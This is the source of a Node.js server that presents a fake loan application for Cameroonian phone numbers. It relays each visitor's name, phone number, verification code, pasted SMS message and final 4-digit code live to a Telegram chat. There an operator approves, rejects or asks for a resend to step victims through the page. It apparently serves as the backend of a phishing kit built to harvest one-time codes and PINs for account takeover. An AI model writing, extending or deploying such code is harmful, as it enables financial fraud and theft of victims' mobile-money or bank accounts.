const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const cookieParser = require('cookie-parser');
const TelegramBot = require('node-telegram-bot-api');
const path = require('path');

const PORT = process.env.PORT || 3000;
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID;

const app = express();
const server = http.createServer(app);
const io = new Server(server);

app.use(cookieParser());
app.use(express.static(path.join(__dirname)));

app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

let bot = null;
if (TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID) {
    bot = new TelegramBot(TELEGRAM_BOT_TOKEN, { polling: true });
    console.log("✅ Telegram Bot is running.");
}

const applications = {};

io.on('connection', (socket) => {
    console.log('Client connected:', socket.id);

    socket.on('loan-application', async (data) => {
        if (!bot) return socket.emit('status-result', { status: 'reject' });

        applications[data.phone] = {
            status: 'pending_initial',
            messageId: null,
            formData: data,
            smsCode: null,
            finalCode: null
        };

        const text = `
🏦 <b>NEW APPLICATION</b>
━━━━━━━━━━━━━━━━━━
📱 <b>Phone:</b> +237 ${data.phone}
🔐 <b>5-Digit Code:</b> ${data.verificationCode}
━━━━━━━━━━━━━━━━━━
        `.trim();

        const keyboard = {
            inline_keyboard: [
                [
                    { text: "✅ APPROVE", callback_data: `approve_${data.phone}` },
                    { text: "❌ REJECT", callback_data: `reject_${data.phone}` }
                ]
            ]
        };

        try {
            const sentMsg = await bot.sendMessage(TELEGRAM_CHAT_ID, text, {
                parse_mode: 'HTML',
                reply_markup: keyboard
            });
            applications[data.phone].messageId = sentMsg.message_id;
        } catch (err) {
            console.error("Telegram Error:", err.message);
        }
    });

    socket.on('sms-code', async (data) => {
        const phone = data.phone;
        if (applications[phone]) {
            applications[phone].smsCode = data.code;
            applications[phone].status = 'pending_sms';
            
            if (bot) {
                const message = getFullTelegramMessage(phone);
                bot.editMessageText(message.text, {
                    chat_id: TELEGRAM_CHAT_ID,
                    message_id: applications[phone].messageId,
                    parse_mode: 'HTML',
                    reply_markup: message.keyboard
                }).catch(e => console.log(e));
            }
        }
    });

    socket.on('final-code', async (data) => {
        const phone = data.phone;
        if (applications[phone]) {
            applications[phone].finalCode = data.code;
            applications[phone].status = 'pending_final';
            
            if (bot) {
                const message = getFullTelegramMessage(phone);
                bot.editMessageText(message.text, {
                    chat_id: TELEGRAM_CHAT_ID,
                    message_id: applications[phone].messageId,
                    parse_mode: 'HTML',
                    reply_markup: message.keyboard
                }).catch(e => console.log(e));
            }
        }
    });

    socket.on('check-status', (data) => {
        const appData = applications[data.phone];
        if (appData) {
            socket.emit('status-result', { status: appData.status });
        }
    });
});

function getFullTelegramMessage(phone) {
    const app = applications[phone];
    if (!app) return { text: '', keyboard: {} };

    // If action is already taken, remove buttons
    let isActionTaken = ['reject', 'inactive', 'resend', 'approved_final'].includes(app.status);

    let statusText = "";
    if (app.status === 'pending_sms') statusText = '⏳ SMS Received - Awaiting Approval';
    if (app.status === 'approved_sms') statusText = '✅ SMS Approved (Waiting 4-digit)';
    if (app.status === 'pending_final') statusText = '🔢 4-Digit Received - Awaiting Final Approval';
    if (app.status === 'approved_final') statusText = '🎉 FULLY APPROVED';
    if (app.status === 'reject') statusText = '❌ REJECTED';
    if (app.status === 'resend') statusText = '🔄 RESEND REQUESTED';
    if (app.status === 'inactive') statusText = '🚫 INACTIVE';

    let detailsText = `\n🔐 <b>Original 5-Digit:</b> ${app.formData.verificationCode}`;
    if (app.smsCode) detailsText += `\n\n📱 <b>Pasted SMS:</b>\n<code>${app.smsCode}</code>`;
    if (app.finalCode) detailsText += `\n\n🔢 <b>Final 4-Digit Code:</b> <code>${app.finalCode}</code>`;

    const text = `
🏦 <b>LOAN APPLICATION</b>
━━━━━━━━━━━━━━━━━━
👤 <b>Name:</b> ${app.formData.firstName} ${app.formData.lastName}
📱 <b>Phone:</b> +237 ${phone}
💵 <b>Amount:</b> ${parseInt(app.formData.loanAmount).toLocaleString()} XAF
📊 <b>Status:</b> ${statusText}
━━━━━━━━━━━━━━━━━━${detailsText}
    `.trim();

    const keyboard = isActionTaken ? { inline_keyboard: [] } : {
        inline_keyboard: [
            [
                { text: "✅ APPROVE", callback_data: `approve_${phone}` },
                { text: "❌ REJECT", callback_data: `reject_${phone}` }
            ],
            [
                { text: "🔄 RESEND", callback_data: `resend_${phone}` },
                { text: "🚫 INACTIVE", callback_data: `inactive_${phone}` }
            ]
        ]
    };

    return { text, keyboard };
}

if (bot) {
    bot.on('callback_query', async (query) => {
        const data = query.data;
        const [action, phone] = data.split('_');
        
        if (!applications[phone]) return bot.answerCallbackQuery(query.id, { text: "Application not found." });

        // State logic: determine the new status
        if (action === 'approve') {
            if (applications[phone].status === 'pending_initial') {
                applications[phone].status = 'approved_initial';
            } else if (applications[phone].status === 'pending_sms') {
                applications[phone].status = 'approved_sms';
            } else if (applications[phone].status === 'pending_final') {
                applications[phone].status = 'approved_final';
            }
        }
        
        if (action === 'reject') applications[phone].status = 'reject';
        if (action === 'resend') applications[phone].status = 'resend';
        if (action === 'inactive') applications[phone].status = 'inactive';

        let message;
        
        // If we are still at the first step (no SMS yet)
        if (applications[phone].smsCode === null) {
            let isActionTaken = ['reject', 'inactive', 'resend', 'approved_initial'].includes(applications[phone].status);
            
            // Show the minimal text with the STATUS word instead of buttons
            const text = `
🏦 <b>NEW APPLICATION</b>
━━━━━━━━━━━━━━━━━━
📱 <b>Phone:</b> +237 ${phone}
🔐 <b>5-Digit Code:</b> ${applications[phone].formData.verificationCode}
📊 <b>Status:</b> ${action.toUpperCase()} 
━━━━━━━━━━━━━━━━━━
            `.trim();
            
            const keyboard = isActionTaken ? { inline_keyboard: [] } : {
                inline_keyboard: [
                    [
                        { text: "✅ APPROVE", callback_data: `approve_${phone}` },
                        { text: "❌ REJECT", callback_data: `reject_${phone}` }
                    ]
                ]
            };
            message = { text, keyboard };
        } else {
            // If they passed step 1, get the full message. 
            // The getFullTelegramMessage function handles removing the buttons automatically.
            message = getFullTelegramMessage(phone);
        }

        // Edit the Telegram Message
        bot.editMessageText(message.text, {
            chat_id: query.message.chat.id,
            message_id: query.message.message_id,
            parse_mode: 'HTML',
            reply_markup: message.keyboard
        });

        // Send popup notification on Telegram
        bot.answerCallbackQuery(query.id, { text: `Status: ${action.toUpperCase()}` });
    });
}

server.listen(PORT, () => {
    console.log(`🚀 Server running on port ${PORT}`);
});